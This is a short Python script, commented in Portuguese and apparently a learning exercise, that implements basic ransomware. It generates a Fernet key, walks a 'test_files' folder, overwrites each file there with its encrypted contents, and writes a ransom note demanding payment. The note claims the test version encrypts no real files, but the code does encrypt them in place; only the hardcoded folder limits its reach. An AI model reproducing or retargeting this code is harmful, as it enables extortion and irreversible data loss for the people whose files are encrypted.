import os 
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
from cryptography.fernet import Fernet

#1 Generate a key for encryption
def generate_key():
    key = Fernet.generate_key()
    with open (os.path.join(BASE_DIR, "encryption_key.key"), "wb") as key_file:
        key_file.write(key)
    return key

#2 carregar a chave de criptografia
def load_key():
    return open(os.path.join(BASE_DIR, "encryption_key.key"), "rb").read()

#3 criptografar um arquivo
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        original_data = file.read()
    encrypted_data = fernet.encrypt(original_data)
    with open(file_path, "wb") as file:
        file.write(encrypted_data)

#4 Encontrar arquivos para criptografar
def find_files_to_encrypt(directory):
    list_of_files = []
    for raiz, _, arquivos in os.walk(directory):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != os.path.basename(__file__) and not nome.endswith(".key"):  # Evitar criptografar o próprio script e a chave
                list_of_files.append(caminho)
    return list_of_files

#5 MENSAGEM DE RANSOMWARE
def create_ransom_message():
    message = """
    Seus arquivos foram criptografados!
    Para descriptografá-los, você precisa pagar um resgate.
    Entre em contato com o suporte para obter instruções de pagamento.
    VERSÃO DE TESTE: Este é um ransomware de teste e não criptografa arquivos reais.
    """
    with open (os.path.join(BASE_DIR, "ransom_message.txt"), "w", encoding="utf-8") as file:
        file.write(message)

#6 Função principal para executar o ransomware
def main():
    target_dir = os.path.join(BASE_DIR, "test_files")
    if not os.path.isdir(target_dir):
        print(f"Erro: pasta não encontrada em {target_dir}")
        return
    generate_key()
    key = load_key()
    files_to_encrypt = find_files_to_encrypt(target_dir)
    for file_path in files_to_encrypt:
        encrypt_file(file_path, key)
    create_ransom_message()
    print("Arquivos criptografados com sucesso! Menssagem de resgate criada.")

if __name__ == "__main__":
    main()

